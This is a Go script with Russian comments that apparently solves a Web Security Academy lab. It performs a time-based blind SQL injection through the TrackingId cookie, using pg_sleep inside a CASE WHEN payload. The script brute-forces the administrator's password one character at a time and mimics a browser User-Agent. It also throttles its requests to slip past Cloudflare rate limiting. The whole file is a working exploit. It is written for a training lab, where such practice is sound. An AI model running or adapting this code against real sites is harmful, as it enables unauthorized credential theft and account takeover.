package main

import (
	"crypto/tls"
	"fmt"
	"io"
	"net/http"
	"strings"
	"time"
)

const (
	labID         = "0ab800aa03740543811c939c00fc00f7" // замени на свой
	sessionCookie = "zH7RHGko31KqdRsgdzVSd6coxmKi2BV1" // замени на свой
	username      = "administrator"
	passwordLen   = 20
	sleepSec      = 10
	thresholdSec  = 8
)

var alphabet = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"

func main() {
	baseURL := fmt.Sprintf("https://%s.web-security-academy.net/", labID)

	// Ключевое: отключаем HTTP/2, форсим HTTP/1.1
	transport := &http.Transport{
		TLSClientConfig: &tls.Config{
			NextProtos: []string{"http/1.1"}, // только HTTP/1.1
		},
		MaxIdleConns:        10,
		IdleConnTimeout:     30 * time.Second,
		DisableCompression:  false,
	}

	client := &http.Client{
		Transport: transport,
		Timeout:   20 * time.Second,
	}

	var password strings.Builder
	fmt.Printf("Взламываем пароль пользователя %s (длина %d)...\n\n", username, passwordLen)

	for pos := 1; pos <= passwordLen; pos++ {
		fmt.Printf("Позиция %2d/%d: ", pos, passwordLen)

		found := false
		for _, ch := range alphabet {
			char := string(ch)
			payload := fmt.Sprintf(
				"'%%3BSELECT+CASE+WHEN+(username='%s'+AND+SUBSTRING(password,%d,1)='%s')+THEN+pg_sleep(%d)+ELSE+pg_sleep(0)+END+FROM+users--",
				username, pos, char, sleepSec,
			)

			req, err := http.NewRequest("GET", baseURL, nil)
			if err != nil {
				fmt.Printf("ошибка запроса: %v\n", err)
				return
			}

			// Человеческий User-Agent как у Burp/Chrome
			req.Header.Set("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36")
			req.Header.Set("Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8")
			req.Header.Set("Accept-Language", "en-US,en;q=0.5")
			req.Header.Set("Cookie", fmt.Sprintf("TrackingId=%s; session=%s", payload, sessionCookie))

			start := time.Now()
			resp, err := client.Do(req)
			elapsed := time.Since(start)

			if err != nil {
				fmt.Printf("\n[!] ошибка на символе '%s': %v\n", char, err)
				// Пауза перед retry
				time.Sleep(2 * time.Second)
				continue
			}
			io.ReadAll(resp.Body)
			resp.Body.Close()

			fmt.Printf(".")

			if elapsed.Seconds() >= float64(thresholdSec) {
				fmt.Printf(" ✓ '%s' (%.1f сек)\n", char, elapsed.Seconds())
				password.WriteString(char)
				found = true
				break
			}
		}

		if !found {
			fmt.Printf(" ✗ символ не найден\n")
			password.WriteString("?")
		}

		// Небольшая пауза между позициями, чтобы Cloudflare не банал
		time.Sleep(500 * time.Millisecond)
	}

	fmt.Printf("\n========================================\n")
	fmt.Printf("Пароль: %s\n", password.String())
	fmt.Printf("========================================\n")
	fmt.Printf("Логин: %s\n", username)
	fmt.Printf("URL: %slogin\n", baseURL)
}
